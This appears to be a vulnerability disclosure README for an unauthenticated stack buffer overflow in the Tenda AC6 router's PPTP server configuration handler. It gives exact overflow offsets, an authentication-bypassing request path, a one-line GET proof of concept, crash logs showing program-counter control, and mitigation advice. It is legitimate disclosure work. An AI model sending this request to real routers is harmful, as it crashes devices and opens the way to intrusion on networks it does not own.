# Tenda AC6 — Pre-Authentication Stack Buffer Overflow in `SetPptpServerCfg` (`startIp` / `endIp`)

| Field | Value |
|---|---|
| **Product** | Tenda AC6 (AC1200 wireless router) |
| **Firmware** | V15.03.05.16 (`US_AC6V1.0BR_V15.03.05.16_multi_TD01`) |
| **Platform** | ARM32 little-endian, uClibc |
| **Vulnerability class** | CWE-121 — Stack-based Buffer Overflow |
| **Related weakness** | CWE-306 — Missing Authentication for Critical Function |
| **CVSS v3.1** | `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` = **8.1 (High)** |
| **Authentication required** | None |
| **Attack vector** | Adjacent network (HTTP management interface) |
| **Impact** | Saved return address control (`pc = 0x41414140`) and denial of service of the root httpd |
| **Status** | Confirmed (vendor httpd under qemu-arm-static) |
| **CVE ID** | *Queued — same root-cause family as CVE24 (AC18); one per day per product/root cause* |
| **Disclosure** | Public advisory (this repository) |

> **Cross-model note.** This is the AC6 build of the same `formSetPPTPServer`
> handler reported for AC18 as CVE24. The code is the same size (1672 bytes) and the
> boundary is identical (384/392 bytes); the crash signatures differ slightly
> (`si_addr=0x407ff23c` at 384 bytes on AC6 vs `NULL` on AC18). Per the batch rule the
> two entries are staggered.

---

## 0. Repository layout

| Path | Content |
|---|---|
| `README.md` | This advisory |
| `poc/setpptpserver_overflow.py` | Sends the control and overflow requests |
| `evidence/terminal-ac6-pptp.png` | Terminal capture of control / boundary / trigger |

---

## 1. Summary

`/goform/SetPptpServerCfg/x.jpg` is reachable without a session cookie.
`formSetPPTPServer` (`0xb36f0`) parses `startIp` and `endIp` into a **384-byte** stack
buffer. A 384-byte value reaches the saved frame; 392 bytes sets the saved return
address to `0x41414140`. `httpd` has no stack canary.

## 2. Affected components

| Item | Value |
|---|---|
| Handler | `formSetPPTPServer` (`0xb36f0`, size 1672) |
| Buffer | 384-byte stack buffer; saved `lr` reachable at 392 bytes |

## 3. Proof of concept

```
GET /goform/SetPptpServerCfg/x.jpg?startIp=<392 bytes>&endIp=192.168.0.20
```

Observed (vendor httpd, qemu-arm-static):

```
control    192.168.0.10   http=200  alive=yes
boundary   A*384          http=200  alive=no   si_addr=0x407ff23c
trigger    A*392          http=200  alive=no   si_addr=0x41414140
```

## 4. Impact

- Unauthenticated stack corruption in the root web server.
- Saved return address / program counter control.
- Denial of service of the management plane.
- No ROP chain or code execution was constructed.

## 5. Mitigation

- Restrict the management interface to a trusted LAN.
- Vendor fix pending: bound the conversions (width limits), validate the address
  format, and require authentication for `SetPptpServerCfg`.

## 6. Evidence and limitations

- Dynamic: control / boundary / trigger runs on the vendor `httpd`.
- Not exercised: physical hardware, WAN-side reachability, ROP beyond the marker PC.

## 7. Timeline

- 2026-12-02 — reproduced; advisory prepared.

## 8. Credit

Liu Puzhennan (@qwq-nm), Chen Hui.

## 9. License

MIT — see `LICENSE`.

## Figures

![Figure 1](evidence/terminal-ac6-pptp.png)

*Figure 1 — AC6 control alive; 384 reaches the saved frame; 392 sets pc=0x41414140.*

![Figure 2](evidence/vendor-01-product-page.png)

*Figure 2 — Tenda official page (01_Tenda官网_AC6产品支持页_CN).*

![Figure 3](evidence/vendor-02-firmware-v15.03.05.16.png)

*Figure 3 — Tenda official page (02_Tenda官网_AC6_V1).*

![Figure 4](evidence/vendor-03-firmware-detail.png)

*Figure 4 — Tenda official page (03_Tenda官网_AC6v1).*

